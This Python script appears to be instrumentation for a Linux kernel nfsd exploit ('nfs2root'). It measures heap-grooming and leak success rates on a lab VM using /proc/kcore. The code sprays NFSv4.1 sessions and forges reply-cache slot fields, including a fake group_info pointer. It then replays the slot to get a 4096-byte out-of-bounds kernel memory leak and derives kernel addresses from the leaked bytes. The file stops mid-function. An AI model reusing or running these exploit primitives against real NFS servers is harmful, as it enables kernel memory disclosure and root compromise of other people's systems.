#!/usr/bin/env python3
"""rate_kestrel.py -- empirical rates for the three open questions on inst-2.

Instrument only: /proc/kcore is ground truth on the disposable lab VM.
Every rate is also reported with the *leak-visible* signal (the 4096-byte OOB
read produced by replaying a two-store armed DRC slot).

Q1  watched kmalloc-64 page (the page after a 0xDE0-anchor slot page) holding
    a run of >=3 consecutive live 14-gid group_infos of the victim, for
    pre-spray sizes 0/4/8/16/48 throwaway 42-slot sessions.
Q2  dead-conn self-links after transport teardown, their lifetime, and the
    rate at which a watched page carries one (base without a slot record).
Q3  free3 reclaim law: dedicated vehicle, 3 forged victims, ONE one-op
    DESTROY, adaptive OPEN spray with re-leak verification.

Constants: 5.10.0-46-cloud-amd64; slot stride 0x60 (kmalloc-96), 42 slots per
page; group_info (14 gids) 0x40 (kmalloc-64); arm copy 100 B at w+0x47;
mid-page arm: succ at 0xDE0 (writer 0xD80), next page at blob+0x1D9 = 3623 B.
"""
import argparse
import collections
import json
import os
import random
import socket
import struct
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, HERE)
sys.path.insert(0, ROOT)

import watch_agent as W                                          # noqa: E402
import nfs2root_final as F                                       # noqa: E402
import perm_inst1 as P                                           # noqa: E402
from kcore import KCore                                          # noqa: E402

UID0 = 4242                      # one uid_base for every victim slot
NG = 14                          # supplemental gids -> 64-byte group_info
SLOT, CHUNK = 0x60, 0x40
NXT = 0x1D9                      # blob offset of the next physical page
VIS = 0x1000 - NXT               # 3623 bytes of the watched page exposed
ARM_T, ARM_W = 0xDE0, 0xD80      # mid-page arm geometry
ARM_REC_OFF = 0x19               # slot record at 0xE40 in the blob
DATALEN = 4096
GROUP_INFO = 0xFFFFFE0000000008
REPLAY_CACHE_LE = 0xFA2A0000


def L(msg=""):
    print(msg, flush=True)


def _js(o):
    """json default: bytes -> hex (kcore blobs never reach the report, but a
    stray bytes field must not kill a whole run)."""
    if isinstance(o, (bytes, bytearray)):
        return bytes(o).hex()
    if isinstance(o, W.Sess):
        return o.sid.hex()
    raise TypeError("not serialisable: %r" % (type(o),))


def wilson(k, n, z=1.96):
    if not n:
        return (0.0, 0.0, 0.0)
    p = k / n
    d = 1 + z * z / n
    c = (p + z * z / (2 * n)) / d
    h = z * ((p * (1 - p) / n + z * z / (4 * n * n)) ** 0.5) / d
    return (p, max(0.0, c - h), min(1.0, c + h))


def pct(k, n):
    p, lo, hi = wilson(k, n)
    return "%5.1f%% [%4.1f,%5.1f]" % (100 * p, 100 * lo, 100 * hi)


# ---------------------------------------------------------------- kcore find
class Finder:
    """Session lookup by 16-byte sessionid, with a hot-window fast path."""

    def __init__(self, kc):
        self.kc = kc
        lo, hi, off = P.direct_seg(kc)
        self.lo, self.hi, self.off = lo, hi, off
        self.last = None
        self.full_scans = 0
        self.full_secs = 0.0

    def _scan_range(self, needle, a, b):
        chunk = 1 << 25
        addr = a
        while addr < b:
            n = min(chunk, b - addr)
            self.kc.f.seek(self.off + (addr - self.lo))
            try:
                data = self.kc.f.read(n)
            except OSError:
                addr += n
                continue
            pos = 0
            while True:
                i = data.find(needle, pos)
                if i < 0:
                    break
                yield addr + i
                pos = i + 1
            addr += n

    def _check(self, va, sid, nslots=42):
        cand = va - P.SE_SESSIONID
        if cand < 0xFFFF800000000000:
            return None
        try:
            arr = self.kc.read(cand + P.SE_SLOTS, 8 * nslots)
            ptrs = struct.unpack("<%dQ" % nslots, arr)
            nx = struct.unpack("<Q", self.kc.read(cand + P.SE_CONNS, 8))[0]
            cl = struct.unpack("<Q", self.kc.read(cand + 0x30, 8))[0]
        except (ValueError, struct.error):
            return None
        # ALL n slot pointers must be canonical: a copy of the sessionid in a
        # request/socket buffer does not have 42 canonical pointers after it.
        if not all(0xFFFF800000000000 <= q < 0xFFFFD00000000000 for q in ptrs):
            return None
        if not (0xFFFF800000000000 <= cl < 0xFFFFD00000000000):
            return None
        if not (nx == cand + P.SE_CONNS or
                0xFFFF800000000000 <= nx < 0xFFFFD00000000000):
            return None
        return cand

    def find(self, sid, nslots=42):
        if self.last:
            w = 0x04000000
            a = max(self.lo, self.last - w)
            b = min(self.hi, self.last + w)
            for va in self._scan_range(sid, a, b):
                c = self._check(va, sid, nslots)
                if c:
                    self.last = c
                    return c
        t0 = time.time()
        for va in self._scan_range(sid, self.lo, self.hi):
            c = self._check(va, sid, nslots)
            if c:
                self.full_scans += 1
                self.full_secs += time.time() - t0
                self.last = c
                return c
        return None


# --------------------------------------------------------------------- lab
class Lab:
    def __init__(self, a):
        self.a = a
        self.kc = KCore()
        self.finder = Finder(self.kc)
        self.rpc = 0
        self.t0 = time.time()
        _orig = W.RPC.call

        def counting(self_, body, flavor=F.AUTH_NULL):
            LAB[0].rpc += 1
            return _orig(self_, body, flavor)
        W.RPC.call = counting
        LAB.append(self)
        self.ch = W.Ch(a.host, a.port, xcheck=True)
        self.ch.carrier = self.ch.create_session(4)
        self.ch.reclaim(self.ch.carrier)
        self.ch.opensid = self.ch.create_session(4)
        W.setup_export(self.ch)
        L("[P0] up %.0fs rpc=%d carrier=%s" % (time.time() - self.t0, self.rpc,
                                               self.ch.carrier.hex()[:16]))

    def cost(self):
        return dict(rpc=self.rpc, secs=round(time.time() - self.t0, 2))

    # ---- victim ---------------------------------------------------------
    def new_throwaway(self, n=42):
        return self.ch.new_session(n, ngids=NG)

    def csess(self, n, ngids=0, gid0=None, uid0=None, prime=True):
        """CREATE_SESSION that also reports the granted maxreqs (the nfsd DRC
        shrinks ca_maxreqs when nfsd_drc_mem_used approaches the limit)."""
        ch = self.ch
        ch.csa[ch.clid] = ch.csa.get(ch.clid, 0) + 1
        st, r, _ = ch.nf.call(F.compound(b"", [F.create_session(
            ch.clid, ch.csa[ch.clid], F.CACHED, n)]))
        st2, ops = F.walk(r)
        if not ops or ops[0][1]:
            raise RuntimeError("CREATE_SESSION(%d) %s" % (n, W.sname(st2)))
        o = ops[0][2]
        sid, mr = r[o:o + 16], F.u32(r, o + 44)
        if uid0 is None:
            uid0 = UID0
        if gid0 is None:
            gid0 = ch.gid_next
            ch.gid_next += max(n, 1) * max(ngids, 1) + 64
            if gid0 > 0xE0000000 or ch.gid_next > 0xE0000000:
                ch.gid_next = 100
        s = W.Sess(sid, min(mr, n), uid0, gid0, ngids,
                   ("%#x@%d" % (gid0, n)))
        s.granted = mr
        if ngids:
            ch.gid_bases[gid0] = "%#x" % gid0
        if prime:
            ch.prime(s)
        return s, mr

    def victim(self, gid0=None, n=42):
        """42 slots, uid 4242+i, unique gid_base, 14 gids per slot."""
        s, mr = self.csess(n, ngids=NG, gid0=gid0)
        if mr < n:
            raise DRC("victim granted %d of %d slots" % (mr, n))
        sess = self.finder.find(s.sid, s.n)
        if not sess:
            raise RuntimeError("victim session not in kcore")
        m = P.map_slots(self.kc, sess, s.n)
        for i, x in enumerate(m):
            x["i"] = i
        return s, sess, m

    def page_anchor_pages(self, m):
        """Pages holding a slot at 0xDE0 whose predecessor 0xD80 is also a
        slot on the same page (the mid-page arm geometry)."""
        by = {x["addr"]: x for x in m}
        out = []
        for x in m:
            if x["off"] != ARM_T:
                continue
            w = by.get(x["addr"] - SLOT)
            if w is None or w["off"] != ARM_W or w["page"] != x["page"]:
                continue
            out.append(dict(page=x["page"], w=w, t=x))
        out.sort(key=lambda d: d["page"], reverse=True)
        return out


LAB = []


class DRC(Exception):
    """nfsd DRC budget exhausted: CREATE_SESSION granted fewer slots."""


# --------------------------------------------------------- watched-page metrics
def chunk_gis(img, gid0, ngids=NG):
    """chunk index -> gi_try result on the 0x40 grid."""
    out = {}
    for c in range(0x1000 // CHUNK):
        g = W.gi_try(img, c * CHUNK, {gid0: "v"}, ngids)
        if g:
            out[c] = g
    return out


def longest_run(chunks, cmin=0, cmax=64):
    cur = 0
    start = None
    best_start, best_len = None, 0
    for c in range(cmin, cmax):
        if c in chunks:
            if cur == 0:
                start = c
            cur += 1
            if cur > best_len:
                best_len, best_start = cur, start
        else:
            cur = 0
    return best_start, best_len


def page_metrics(lab, gid0, page, live_set, all_bases=None):
    all_bases = all_bases or {gid0: "v"}
    """Everything kcore knows about the watched page (ground truth)."""
    img = lab.kc.read(page, 0x1000)
    ch = chunk_gis(img, gid0)
    run_all = longest_run(ch)
    # visible part: chunk c must end at (c+1)*0x40 <= VIS
    cmax_vis = VIS // CHUNK
    run_vis = longest_run({c: g for c, g in ch.items() if c < cmax_vis},
                          0, cmax_vis)
    live = {c: g for c, g in ch.items()
            if page + c * CHUNK in live_set}
    run_live = longest_run(live)
    run_live_vis = longest_run({c: g for c, g in live.items()
                                if c < cmax_vis}, 0, cmax_vis)
    kind, rep = W.page_kind_of(img, {gid0: "v"})
    # any of our sessions (pre-spray bases included): is the page a GI page?
    anyg = {}
    for c in range(0x1000 // CHUNK):
        g = W.gi_try(img, c * CHUNK, all_bases, NG)
        if g:
            anyg[c] = g
    run_any = longest_run(anyg, 0, cmax_vis)
    return dict(page=page, run=run_all[1], run_at=run_all[0],
                run_vis=run_vis[1], run_vis_at=run_vis[0],
                run_live=run_live[1], run_live_vis=run_live_vis[1],
                n_gi=len(ch), n_live=len(live), cmax_vis=cmax_vis,
                kind=kind, idx=sorted(g["idx"] for g in ch.values()),
                n_conn=len(rep["conns"]), n_ours_any=len(anyg),
                run_any_vis=run_any[1], run_any_at=run_any[0],
                n_zero=rep["zeros"], n_c64=rep["c64"])


def vote_feasible(lab, m, gid0, anchor):
    """Can the exploit get >=2 agreeing, index-consistent win_base votes?

    Computed from kcore truth: the slot at 0xE40 (idx 38) has its cr_uid
    overwritten by the 100-byte arm copy (payload ends at 0xE2B), so only the
    records at 0xEA0/0xF00/0xF60 (idx 39/40/41) can vote.  A vote is
    (record.gi == watched_page + o) with gi_try(watched[o]).idx == record idx.
    """
    page, t = anchor["page"], anchor["t"]
    taddr = t["addr"]
    wb = taddr + 0x47
    np_ = page + 0x1000
    img = lab.kc.read(np_, 0x1000)
    votes = collections.Counter()
    detail = []
    for x in m:
        # every slot above the armed successor is visible; the 100-byte arm
        # copy runs [t-0x19, t+0x4B) and does NOT reach t+0x60 (measured).
        if x["page"] != page or x["off"] <= ARM_T:
            continue
        idx = x["uid"] - UID0
        g = x["gi"]
        if not (np_ <= g < np_ + VIS):
            continue
        o = g - np_
        if o % CHUNK:
            continue
        gg = W.gi_try(img, o, {gid0: "v"})
        if not gg or gg["idx"] != idx:
            detail.append((idx, "mismatch"))
            continue
        # blob offset of the chunk is NXT + (g - np_); win_base = g - bloboff
        base = g - (NXT + o)
        votes[base] += 1
        detail.append((idx, "vote"))
    top = votes.most_common(1)[0] if votes else (None, 0)
    return dict(votes={"%#x" % k: v for k, v in votes.items()},
                n_records=len(detail), n_votes=sum(votes.values()),
                agree2=bool(top[1] >= 2), top="%#x" % top[0] if top[0] else None,
                top_eq_truth=(top[0] == wb) if top[0] else False,
                idx_voting=[d[0] for d in detail if d[1] == "vote"],
                detail=detail)


# ------------------------------------------------------------------ Q1
def q1_victim(lab, prespray=0, arm=False, max_arm=4, recycle=False):
    """One victim: kcore ground truth on every 0xDE0-anchor watched page,
    plus (optionally) the leak-visible signal from a two-store arm."""
    ch = lab.ch
    t0 = time.time()
    r0 = lab.rpc
    pre = []
    for _ in range(prespray):
        ps, mr = lab.csess(42, ngids=NG)
        if mr < 42:
            raise DRC("pre-spray granted %d" % mr)
        pre.append(ps)
    s, sess, m = lab.victim()
    pages = collections.Counter(x["page"] for x in m)
    anchors = lab.page_anchor_pages(m)
    live = set(x["gi"] for x in m if x["gi"] > 0xFFF)
    rows = []
    for an in anchors:
        r = page_metrics(lab, s.gid0, an["page"] + 0x1000, live,
                         dict(lab.ch.gid_bases))
        r["vote"] = vote_feasible(lab, m, s.gid0, an)
        r["anchor_page"] = an["page"]
        r["t_off"] = an["t"]["off"]
        rows.append(r)
    row = dict(sid=s.sid.hex(), gid0=s.gid0, seeded=len(pre),
               nslots=s.n, nsess_pages=len(pages),
               slots_per_page=dict(pages),
               anchors=len(anchors),
               pages=[dict(kind=r["kind"], run=r["run"], run_vis=r["run_vis"],
                           run_live_vis=r["run_live_vis"], n_gi=r["n_gi"],
                           n_live=r["n_live"], n_conn=r["n_conn"],
                           n_ours=r["n_ours_any"], run_any=r["run_any_vis"],
                           idx=r["idx"][:16],
                           vote=dict(n_votes=r["vote"]["n_votes"],
                                     n_records=r["vote"]["n_records"],
                                     agree2=r["vote"]["agree2"],
                                     top_eq=r["vote"]["top_eq_truth"],
                                     idx_voting=r["vote"]["idx_voting"]))
                      for r in rows],
               run3_any=any(r["run_live_vis"] >= 3 for r in rows),
               run3_all=any(r["run"] >= 3 for r in rows),
               vote2=any(r["vote"]["agree2"] for r in rows),
               vote2_truth=any(r["vote"]["agree2"] and r["vote"]["top_eq_truth"]
                               for r in rows),
               joint=any(r["run_live_vis"] >= 3 and r["vote"]["agree2"]
                         and r["vote"]["top_eq_truth"] for r in rows),
               joint_leak=any(r["run_live_vis"] >= 3 and r["vote"]["agree2"]
                              for r in rows),
               rpc=lab.rpc - r0, secs=round(time.time() - t0, 2),
               _pre=pre if recycle else [])
    # leak-visible subset: arm up to max_arm anchor pages
    if arm and anchors:
        arms = []
        for an in anchors[:max_arm]:
            try:
                arms.append(arm_anchor(lab, s, an))
            except Exception as exc:                        # noqa: BLE001
                arms.append(dict(err=repr(exc)))
                break
        row["arms"] = arms
        row["arm_run3"] = any(a.get("run_vis", 0) >= 3 for a in arms)
        row["arm_vote2"] = any(a.get("agree2") for a in arms)
        row["arm_joint"] = any(a.get("run_vis", 0) >= 3 and a.get("agree2")
                               for a in arms)
        row["arm_joint_truth"] = any(a.get("run_vis", 0) >= 3
                                     and a.get("agree2") and a.get("top_eq")
                                     for a in arms)
    return row


def armed_ok(t):
    return (t["seqid"] == 0x532700 and t["datalen"] == DATALEN
            and t["opcnt"] == 1 and t["flags"] == 0x0E
            and t["uid"] == 0xFFFFFFFF and t["gid"] == 0xFFFFFFFF
            and t["gi"] == GROUP_INFO)


def arm_anchor(lab, s, an):
    """Two-store arm on the 0xDE0 anchor, replay, then everything from the
    blob (the leak-visible signal).  The replay is sent ONLY when kcore shows
    the four forged fields plus the AUTH_NULL cred: a store path on a
    GROUP_INFO cred would put_group_info() the RO IDT page (#PF).  The
    successor is never stored or destroyed."""
    ch, kc = lab.ch, lab.kc
    w, t = an["w"], an["t"]
    waddr, taddr = w["addr"], t["addr"]
    wi = w["i"]
    kcwin = kc.read(taddr + 0x47, DATALEN)
    kcg = chunk_gis(kcwin[NXT:], s.gid0)
    kc_run = longest_run(kcg, 0, VIS // CHUNK)
    ch.store(s, wi, F.corrupt_tag(DATALEN))
    ch.store(s, wi, F.short_tag(GROUP_INFO))
    after = P.read_slot(kc, taddr)
    if not armed_ok(after):
        try:
            ch.store(s, wi, W.Ch.disarm_tag())
        except Exception:                                   # noqa: BLE001
            pass
        return dict(err="arm fields", armed=False, slot=dict(
            seqid="%#x" % after["seqid"], status="%#x" % after["status"],
            datalen=after["datalen"], opcnt=after["opcnt"],
            flags=after["flags"], gi="%#x" % after["gi"]),
            kc_run_vis=kc_run[1], kc_n_gi=len(kcg))
    q = after["seqid"]
    st, blob = ch.replay(s, t["i"], q)
    try:
        ch.store(s, wi, W.Ch.disarm_tag())
    except Exception:                                       # noqa: BLE001
        pass
    if not blob or len(blob) < DATALEN:
        return dict(err="no blob", status=st, seqid="%#x" % q,
                    kc_run_vis=kc_run[1], kc_n_gi=len(kcg))
    b = blob[-DATALEN:] if len(blob) > DATALEN else blob
    img = b[NXT:]
    gch = chunk_gis(img, s.gid0)
    run_vis = longest_run(gch, 0, VIS // CHUNK)
    v = W_vote_base(b, s.gid0, taddr + 0x47)
    nd = sum(1 for i in range(min(len(b), DATALEN)) if b[i] != kcwin[i])
    return dict(status=st, seqid="%#x" % q, armed=True,
                blob_eq_kcore=(nd == 0), ndiff=nd,
                kc_run_vis=kc_run[1], kc_n_gi=len(kcg),
                n_gi=len(gch),
                idx=sorted(g["idx"] for g in gch.values())[:16],
                run_vis=run_vis[1], run_at=run_vis[0],
                agree2=v["agree2"], top_eq=v["top_eq_truth"],
                votes=v["votes"], J=v["J"])


def m_index(an, x):
    return x["i"]


def W_vote_base(blob, gid0, truth_base=None, ngids=NG):
    """Leak-only win_base vote (same arithmetic as hard_inst2.vote_base but
    with uid_base 4242 and a single victim gid_base)."""
    recs, j = [], 0
    while j <= 80:
        r = W.slot_rec(blob, ARM_REC_OFF + SLOT * j)
        if not r:
            break
        recs.append(r)
        j += 1
    gis = W.gi_scan(blob, {gid0: "v"}, ngids)
    votes = collections.Counter()
    for r in recs:
        i = r["uid"] - UID0
        for g in gis:
            if g["idx"] != i:
                continue
            votes[r["gi"] - g["o"]] += 1
    cand = []
    for wb, nv in votes.most_common():
        off = (wb - 0x47) & 0xFFF
        if off % SLOT:
            continue
        if any((wb + g["o"]) % CHUNK for g in gis):
            continue
        cand.append((wb, nv))
    top = cand[0] if cand else (None, 0)
    return dict(J=len(recs), n_gi=len(gis), votes={"%#x" % k: v
                                                   for k, v in votes.items()},
                cand=cand[:4], agree2=bool(top[1] >= 2),
                top_eq_truth=(top[0] is not None and top[0] == truth_base))


def mode_q1(a):
    lab = Lab(a)
    cells = [int(x) for x in a.cells.split(",")]
    out = {}
    for pre in cells:
        rows = []
        t0 = time.time()
        r0 = lab.rpc
        fails = 0
        drc_hit = False
        while len(rows) < a.n and len(rows) + fails < a.n * 3:
            try:
                row = q1_victim(lab, pre, arm=a.arm,
                                recycle=bool(getattr(a, "recycle", 0)))
                rows.append(row)
                if getattr(a, "recycle", 0):
                    for ps in row.pop("_pre", []):
                        try:
                            lab.ch.destroy(ps.sid)
                        except (OSError, RuntimeError):
                            pass
            except DRC as exc:
                L("[q1/%d] DRC cap at %d victims: %r" % (pre, len(rows), exc))
                drc_hit = True
                break
            except (OSError, RuntimeError, socket.timeout, ValueError) as exc:
                fails += 1
                L("[q1/%d] ABORT %r (fails=%d)" % (pre, exc, fails))
                if fails > 12:
                    break
                time.sleep(0.5)
            if len(rows) % 10 == 0 and rows:
                L("[q1/%d] %d victims %.1fs rpc=%d"
                  % (pre, len(rows), time.time() - t0, lab.rpc - r0))
                try:
                    tmp = dict(out)
                    tmp[pre] = dict(agg=dict(pre=pre, n=len(rows),
                                             partial=True), rows=rows)
                    with open(a.json + ".part", "w") as fh:
                        json.dump(tmp, fh, indent=1, default=_js)
                except (OSError, TypeError):
                    pass
        n = len(rows)
        agg = dict(pre=pre, n=n, fails=fails, drc_hit=drc_hit,
                   recycle=getattr(a, "recycle", 0),
                   rpc=lab.rpc - r0, secs=round(time.time() - t0, 2))
        agg["anchor"] = sum(1 for r in rows if r["anchors"])
        agg["run3"] = sum(1 for r in rows if r["run3_any"])
        agg["run3_all"] = sum(1 for r in rows if r["run3_all"])
        agg["vote2"] = sum(1 for r in rows if r["vote2"])
        agg["vote2_truth"] = sum(1 for r in rows if r["vote2_truth"])
        agg["joint"] = sum(1 for r in rows if r["joint"])
        agg["joint_leak"] = sum(1 for r in rows if r["joint_leak"])
        armed = [r for r in rows if r.get("arms")]
        agg["armed"] = len(armed)
        agg["arm_run3"] = sum(1 for r in armed if r.get("arm_run3"))
        agg["arm_vote2"] = sum(1 for r in armed if r.get("arm_vote2"))
        agg["arm_joint"] = sum(1 for r in armed if r.get("arm_joint"))
        agg["pages_kind"] = collections.Counter(
            p["kind"] for r in rows for p in r["pages"])
        agg["mean_slots_per_page"] = round(
            sum(len(r["slots_per_page"]) and
                (sum(r["slots_per_page"].values()) /
                 len(r["slots_per_page"])) for r in rows) / max(n, 1), 2)
        agg["one_page"] = sum(1 for r in rows if r["nsess_pages"] == 1)
        agg["any_gi_page"] = sum(1 for r in rows
                                 if any(p["n_ours"] > 0 for p in r["pages"]))
        agg["any_run3"] = sum(1 for r in rows
                              if any(p["run_any"] >= 3 for p in r["pages"]))
        agg["spp_hist"] = collections.Counter(
            c for r in rows for c in r["slots_per_page"].values())
        out[pre] = dict(agg=agg, rows=rows)
        L("[q1/%d] n=%d anchors=%d run3=%d(%s) vote2=%d(%s) joint=%d(%s) "
          "arm: run3=%d/%d joint=%d costs rpc=%d %.0fs"
          % (pre, n, agg["anchor"], agg["run3"], pct(agg["run3"], n),
             agg["vote2"], pct(agg["vote2"], n), agg["joint"],
             pct(agg["joint"], n), agg["arm_run3"], agg["armed"],
             agg["arm_joint"], agg["rpc"], agg["secs"]))
        with open(a.json, "w") as fh:
            json.dump(out, fh, indent=1, default=_js)
    return 0


# ------------------------------------------------------------------ Q2
def q64(b, o):
    return struct.unpack_from("<Q", b, o)[0]


def is_mod(p):
    return W.is_mod(p)


def sock_close(nf):
    try:
        nf.s.shutdown(socket.SHUT_WR)
    except OSError:
        pass
    nf.close()


def sess_conns(kc, sess):
    """Walk se_conns (head at sess+0x98); entries are cn_persession at +0."""
    head = sess + P.SE_CONNS
    cur = q64(kc.read(head, 16), 0)
    out = []
    for _ in range(128):
        if cur == head or not (0xFFFF800000000000 <= cur < 0xFFFFD00000000000):
            break
        out.append(cur)
        cur = q64(kc.read(cur, 16), 0)
    return out


def conn_raw(kc, addr):
    try:
        raw = kc.read(addr, CHUNK)
    except ValueError:
        return None
    cb = q64(raw, 0x28)
    d = dict(addr=addr, raw=raw, cb=cb, q0=q64(raw, 0), q8=q64(raw, 8),
             xp=q64(raw, 0x10), nx=q64(raw, 0x18), pr=q64(raw, 0x20),
             ses=q64(raw, 0x30), flags=raw[0x38],
             mod=is_mod(cb),
             self_pers=(q64(raw, 0) == addr and q64(raw, 8) == addr),
             self_u=(q64(raw, 0x18) == addr + 0x18),
             fp=raw[0x20:0x28])
    return d


POISON1, POISON2 = 0xdead000000000100, 0xdead000000000122


def dead_sig(d):
    """MEASURED teardown signature: cn_persession is list_del()ed (LIST_POISON1
    /2 at +0x00/+0x08), cn_xpt_user.list is list_del_init()ed (next = own+0x18
    at +0x18, prev overwritten by the kfree freepointer at +0x20), the module
    callback (+0x28) and cn_session (+0x30) survive."""
    return bool(d and d["mod"] and d["nx"] == d["addr"] + 0x18)


def scan_page_conns(img, page):
    out = []
    for c in range(0x1000 // CHUNK):
        o = c * CHUNK
        cb = q64(img, o + 0x28) if o + 0x30 <= len(img) else 0
        if not is_mod(cb):
            continue
        addr = page + o
        out.append(dict(o=o, c=c, addr=addr, cb=cb, q0=q64(img, o),
                        q8=q64(img, o + 8), xp=q64(img, o + 0x10),
                        nx=q64(img, o + 0x18), pr=q64(img, o + 0x20),
                        ses=q64(img, o + 0x30), flags=img[o + 0x38],
                        self_pers=(q64(img, o) == addr
                                   and q64(img, o + 8) == addr),
                        self_u=(q64(img, o + 0x18) == addr + 0x18)))
    return out


def q2_verify(lab):
    """Part A: exact fields of a torn-down conn, lifetime, leak visibility."""
    ch, kc = lab.ch, lab.kc
    out = dict()
    # session created on its own transport (conn #1), then BIND a second
    # transport (conn #2); the new entry is identified by set difference.
    nf0 = ch.new_sock()
    sid = ch.create_session(4, sock=nf0)
    sess = lab.finder.find(sid, 4)
    out["sess"] = "%#x" % sess
    time.sleep(0.05)
    cl0 = sess_conns(kc, sess)
    out["se_conns_after_create"] = ["%#x" % x for x in cl0]
    nf = ch.new_sock()
    st, ops = ch.bind_conn(sid, nf)
    out["bind"] = [st, ops]
    time.sleep(0.05)
    cl = sess_conns(kc, sess)
    out["se_conns"] = ["%#x" % x for x in cl]
    new = [c for c in cl if c not in cl0]
    if not new:
        out["err"] = "no new conn on se_conns"
        return out
    addr = new[0]
    out["conn_of_closed_socket"] = "%#x" % addr
    before = conn_raw(kc, addr)
    out["before"] = {k: ("%#x" % v if isinstance(v, int)
                        else (v.hex() if isinstance(v, bytes) else v))
                     for k, v in before.items() if k != "raw"}
    # close it and watch
    t0 = time.time()
    sock_close(nf)
    first, dead_at, samples = None, None, []
    while time.time() - t0 < 12.0:
        d = conn_raw(kc, addr)
        if d and d["raw"] != before["raw"]:
            if first is None:
                first = (time.time() - t0, d)
            if dead_sig(d):
                dead_at = time.time() - t0
                break
        time.sleep(0.02)
    out["t_first_change"] = None if first is None else round(first[0], 3)
    out["t_dead_sig"] = None if dead_at is None else round(dead_at, 3)
    d = conn_raw(kc, addr)
    out["after"] = None if not d else {
        k: ("%#x" % v if isinstance(v, int)
            else (v.hex() if isinstance(v, bytes) else v))
        for k, v in d.items() if k != "raw"}
    out["dead_sig"] = dead_sig(d)
    # lifetime: idle 2 s, then churn (bind 8 conns + prime 1 GI session)
    t1 = time.time()
    still = True
    while time.time() - t1 < 2.0:
        dd = conn_raw(kc, addr)
        still = dead_sig(dd)
        if not still:
            break
        time.sleep(0.02)
    out["idle_2s_alive"] = still
    churn = []
    t2 = time.time()
    for _ in range(8):
        x = ch.new_sock()
        try:
            ch.bind_conn(sid, x)
        except Exception:                                   # noqa: BLE001
            pass
        churn.append(x)
    g = ch.new_session(42, ngids=NG)
    gone_at, replaced = None, None
    while time.time() - t2 < 8.0:
        dd = conn_raw(kc, addr)
        if not dead_sig(dd):
            gone_at = time.time() - t2
            replaced = None if not dd else dict(
                mod=dd["mod"], q0="%#x" % dd["q0"], q8="%#x" % dd["q8"],
                nx="%#x" % dd["nx"], cb="%#x" % dd["cb"],
                ng=None if not dd["mod"] else None,
                gi=bool(W.gi_try(dd["raw"], 0, dict(ch.gid_bases))))
            break
        time.sleep(0.01)
    out["churn_t_gone"] = None if gone_at is None else round(gone_at, 3)
    out["churn_replaced"] = replaced
    out["churn_allocated"] = len(churn) * 1 + 42
    # leak visibility: find a slot page of the victim whose next page holds
    # this dead conn?  The dead conn page is a kmalloc-64 page; use the
    # watched-page machinery on every anchor of this (4-slot) session is not
    # possible; instead report the raw signature the leak would copy.
    out["leak_bytes_sample"] = None
    dd = conn_raw(kc, addr)
    if dd:
        # what a 4096-byte window would show for this chunk if it covered it
        out["leak_bytes_sample"] = dict(off="o", chunk=dd["raw"][:0x30].hex())
    try:
        sock_close(nf)
    except Exception:                                       # noqa: BLE001
        pass
    for x in churn:
        sock_close(x)
    return out


def q2_probe(lab):
    """Trigger ONE conn teardown (shutdown(SHUT_WR) only, socket kept open)
    and sample its chunk at 1 ms granularity: does the list_del_init self-link
    state ever exist?  For how long?  Who takes the chunk afterwards?"""
    ch, kc = lab.ch, lab.kc
    out = dict(samples=[])
    nf0 = ch.new_sock()
    sid = ch.create_session(4, sock=nf0)
    sess = lab.finder.find(sid, 4)
    cl0 = sess_conns(kc, sess)
    nf = ch.new_sock()
    st, ops = ch.bind_conn(sid, nf)
    time.sleep(0.05)
    cl = sess_conns(kc, sess)
    new = [c for c in cl if c not in cl0]
    if not new:
        out["err"] = "no conn"
        return out
    addr = new[0]
    before = kc.read(addr, CHUNK)
    out["before"] = dict(q0="%#x" % q64(before, 0), q8="%#x" % q64(before, 8),
                         nx="%#x" % q64(before, 0x18),
                         pr="%#x" % q64(before, 0x20),
                         cb="%#x" % q64(before, 0x28),
                         ses="%#x" % q64(before, 0x30))
    try:
        nf.s.shutdown(socket.SHUT_WR)
    except OSError:
        pass
    t0 = time.time()
    prev = None
    first_self = None
    while time.time() - t0 < 1.5:
        raw = kc.read(addr, CHUNK)
        if raw != before and raw != prev:
            prev = raw
            self_any = (q64(raw, 0) == addr or q64(raw, 8) == addr
                        or q64(raw, 0x18) == addr + 0x18)
            rec = dict(t="%.4f" % (time.time() - t0),
                       q0="%#x" % q64(raw, 0), q8="%#x" % q64(raw, 8),
                       nx="%#x" % q64(raw, 0x18), pr="%#x" % q64(raw, 0x20),
                       cb="%#x" % q64(raw, 0x28), ses="%#x" % q64(raw, 0x30),
                       self_any=self_any,
                       mod=is_mod(q64(raw, 0x28)))
            out["samples"].append(rec)
            if self_any and first_self is None:
                first_self = rec["t"]
        time.sleep(0.001)
    out["first_self"] = first_self
    out["n_samples"] = len(out["samples"])
    try:
        nf.s.close()
    except OSError:
        pass
    return out


def q2_rate(lab, n, N, M, arm=True, tdcap=4.0):
    """Per victim: bind N conns on fresh sockets, close M; is the watched page
    (after a 0xDE0 anchor) a kmalloc-64 page holding a dead conn self-link?"""
    ch, kc = lab.ch, lab.kc
    rows = []
    t0 = time.time()
    r0 = lab.rpc
    fails = 0
    while len(rows) < n and fails < 20:
        try:
            s, sess, m = lab.victim()
            live = set(x["gi"] for x in m if x["gi"] > 0xFFF)
            socks = []
            for _ in range(N):
                x = ch.new_sock()
                st, ops = ch.bind_conn(s.sid, x)
                socks.append((x, st, ops))
            ok = sum(1 for _, st, ops in socks if not st and not ops)
            cb = sess_conns(kc, sess)
            closed = 0
            t_cl = time.time()
            for x, st, ops in socks[:M]:
                if not st and not ops:
                    sock_close(x)
                    closed += 1
            # wait for the teardown: poll the session's conn chunks
            dead_n, t_dead = 0, None
            cap = tdcap
            while time.time() - t_cl < cap:
                dead_n = sum(1 for a in cb if dead_sig(conn_raw(kc, a)))
                if dead_n >= closed:
                    t_dead = time.time() - t_cl
                    break
                time.sleep(0.01)
            if t_dead is None:
                t_dead = time.time() - t_cl
            prow0 = dict(t_teardown=round(t_dead, 3), dead_found=dead_n,
                         n_conn_chunks=len(cb))
            time.sleep(0.05)
            flags = struct.unpack("<I", kc.read(sess + P.SE_FLAGS, 4))[0]
            anchors = lab.page_anchor_pages(m)
            anchor_pages = set(an["page"] for an in anchors)
            prow = []
            for sp in sorted(set(x["page"] for x in m)):
                page = sp + 0x1000
                an = dict(page=sp, w=None, t=None)
                for a2 in anchors:
                    if a2["page"] == sp:
                        an = a2
                        break
                img = kc.read(page, 0x1000)
                conns = scan_page_conns(img, page)
                dead = [c for c in conns if c["self_u"] or c["self_pers"]]
                dfull = [c for c in conns
                         if c["self_u"] and c["self_pers"]]
                gi = chunk_gis(img, s.gid0)
